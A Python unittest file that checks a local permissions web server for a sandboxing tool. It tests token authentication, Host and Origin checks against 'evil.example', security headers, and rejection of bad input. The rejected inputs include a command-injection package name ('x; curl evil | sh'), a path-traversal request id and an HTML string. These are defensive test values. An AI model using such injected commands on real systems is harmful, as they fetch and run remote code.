"""The permissions page's server: who it answers, and that the rules of the policy hold through it."""
import http.client
import json
import os
import threading
import unittest
from http.server import ThreadingHTTPServer

from helpers import TempHome
from llmc import policy, ui


class Page(TempHome):
    def setUp(self):
        super().setUp()
        self.srv = ui.Server()
        self.srv.refresh_backend = lambda force=False: None           # no podman calls from unit tests
        self.httpd = ThreadingHTTPServer(("127.0.0.1", 0), ui.make_handler(self.srv))
        self.srv.port = self.httpd.server_address[1]
        threading.Thread(target=self.httpd.serve_forever, daemon=True).start()

    def tearDown(self):
        self.httpd.shutdown()
        self.httpd.server_close()
        super().tearDown()

    def call(self, method, path, body=None, token=True, headers=None):
        c = http.client.HTTPConnection("127.0.0.1", self.srv.port, timeout=10)
        h = {"Host": f"127.0.0.1:{self.srv.port}"}
        if token:
            h["X-LLMC-Token"] = self.srv.token if token is True else token
        if body is not None:
            h["Content-Type"] = "application/json"
        h.update(headers or {})
        c.request(method, path, json.dumps(body) if body is not None else None, h)
        r = c.getresponse()
        data = r.read()
        c.close()
        try:
            return r.status, json.loads(data), r
        except ValueError:
            return r.status, data, r

    def test_needs_the_key(self):
        self.assertEqual(self.call("GET", "/api/state", token=False)[0], 401)
        self.assertEqual(self.call("GET", "/api/state", token="guess")[0], 401)
        self.assertEqual(self.call("POST", "/api/folder", {"path": self.proj, "access": "rw"}, token=False)[0], 401)
        self.assertEqual(policy.load()["folders"], [])
        self.assertEqual(self.call("GET", "/api/state")[0], 200)

    def test_the_key_is_not_in_any_response(self):
        for path in ("/", "/app.js", "/app.css"):
            status, data, _ = self.call("GET", path, token=False)
            self.assertEqual(status, 200)
            self.assertNotIn(self.srv.token.encode(), data)
        self.assertNotIn(self.srv.token, json.dumps(self.call("GET", "/api/state")[1]))

    def test_answers_only_as_127_0_0_1(self):
        # A page elsewhere that points a name of its own at 127.0.0.1 arrives with that name as Host.
        self.assertEqual(self.call("GET", "/api/state", headers={"Host": "evil.example:1234"})[0], 403)
        self.assertEqual(self.call("GET", "/", token=False, headers={"Host": "evil.example"})[0], 403)

    def test_refuses_other_sites(self):
        s = self.call("POST", "/api/folder", {"path": self.proj, "access": "rw"}, headers={"Origin": "https://evil.example"})
        self.assertEqual(s[0], 403)
        c = http.client.HTTPConnection("127.0.0.1", self.srv.port, timeout=10)      # a form post: no JSON type
        c.request("POST", "/api/folder", json.dumps({"path": self.proj, "access": "rw"}),
                  {"Host": f"127.0.0.1:{self.srv.port}", "X-LLMC-Token": self.srv.token, "Content-Type": "text/plain"})
        r = c.getresponse()
        r.read()
        c.close()
        self.assertEqual(r.status, 400)
        self.assertEqual(policy.load()["folders"], [])

    def test_security_headers(self):
        r = self.call("GET", "/", token=False)[2]
        self.assertIn("default-src 'self'", r.getheader("Content-Security-Policy"))
        self.assertEqual(r.getheader("X-Frame-Options"), "DENY")
        self.assertEqual(r.getheader("Cache-Control"), "no-store")

    def test_folders_through_the_page_obey_the_same_rules(self):
        self.assertEqual(self.call("POST", "/api/folder", {"path": self.proj, "access": "rw"})[0], 200)
        self.assertEqual(policy.effective(policy.load(), self.proj), "rw")
        for bad in ("~", "/", os.environ["LLMC_HOME"], os.environ["LLMC_REAL_FREEHAND_HOME"], "", "relative\nline"):
            s, data, _ = self.call("POST", "/api/folder", {"path": bad, "access": "rw"})
            self.assertEqual(s, 400, bad)
            self.assertTrue(data["error"])
        self.assertEqual(self.call("POST", "/api/folder", {"path": self.proj, "access": "everything"})[0], 400)
        self.assertEqual(self.call("POST", "/api/folder-remove", {"path": self.proj})[0], 200)
        self.assertEqual(policy.load()["folders"], [])

    def test_switches_tools_packages_env(self):
        self.assertEqual(self.call("POST", "/api/option", {"id": "localhost", "on": True})[0], 200)
        self.assertEqual(self.call("POST", "/api/option", {"id": "nope", "on": True})[0], 400)
        self.assertEqual(self.call("POST", "/api/backend", {"name": "native"})[0], 200)
        self.assertEqual(self.call("POST", "/api/backend", {"name": "vm"})[0], 400)
        self.assertEqual(self.call("POST", "/api/tool", {"backend": "container", "id": "go", "on": True})[0], 200)
        self.assertEqual(self.call("POST", "/api/tool", {"backend": "container", "id": "nope", "on": True})[0], 400)
        self.assertEqual(self.call("POST", "/api/package", {"name": "ffmpeg"})[0], 200)
        self.assertEqual(self.call("POST", "/api/package", {"name": "x; curl evil | sh"})[0], 400)
        self.assertEqual(self.call("POST", "/api/env", {"name": "MY_VAR"})[0], 200)
        self.assertEqual(self.call("POST", "/api/env", {"name": "A=B"})[0], 400)
        self.assertEqual(self.call("POST", "/api/engine", {"name": "docker"})[0], 200)
        self.assertEqual(self.call("POST", "/api/engine", {"name": "docker; true"})[0], 400)
        p = policy.load()
        self.assertTrue(p["options"]["localhost"])
        self.assertEqual((p["backend"], p["container"]["tools"], p["container"]["packages"], p["env"]),
                         ("native", {"go": True}, ["ffmpeg"], ["MY_VAR"]))
        self.assertEqual(p["container"]["engine"], "docker")
        state = self.call("GET", "/api/state")[1]
        self.assertEqual(state["backend"], "native")
        self.assertEqual((state["container"]["engine"], state["container"]["engine_setting"]), ("docker", "docker"))
        self.assertEqual(sorted(state["container"]["engines"]), ["docker", "podman"])
        self.assertIn("deny default", self.call("GET", "/api/preview?backend=native")[1]["text"])

    def test_skills(self):
        one = os.path.join(self.base, "one")
        os.makedirs(one)
        self.assertEqual(self.call("POST", "/api/skill", {"path": one})[0], 400)          # no SKILL.md: not a skill
        open(os.path.join(one, "SKILL.md"), "w").close()
        self.assertEqual(self.call("POST", "/api/skill", {"path": one})[0], 200)
        self.assertEqual(self.call("POST", "/api/skill", {"path": os.environ["LLMC_HOME"]})[0], 400)
        self.assertEqual(self.call("GET", "/api/state")[1]["skills"], [{"path": one, "skills": ["one"], "left_out": []}])
        self.assertEqual(self.call("POST", "/api/skill", {"path": one, "remove": True})[0], 200)
        self.assertEqual(policy.load()["skills"], [])

    def test_a_request_from_the_sandbox_shows_up_and_can_be_approved(self):
        from llmc import prep
        d = prep.dirs("native")["requests"]
        d.mkdir(parents=True)
        (d / "5-5.req").write_text(f"rw\n{self.proj}\n<b>trust me</b>\n")
        req = self.call("GET", "/api/state")[1]["requests"]
        self.assertEqual((req[0]["path"], req[0]["reason"]), (self.proj, "<b>trust me</b>"))    # shown as text by the page
        self.assertEqual(self.call("POST", "/api/request", {"id": "5-5", "action": "ro"})[0], 200)
        self.assertEqual(policy.effective(policy.load(), self.proj), "ro")
        self.assertEqual(self.call("POST", "/api/request", {"id": "../../x", "action": "rw"})[0], 400)


if __name__ == "__main__":
    unittest.main()
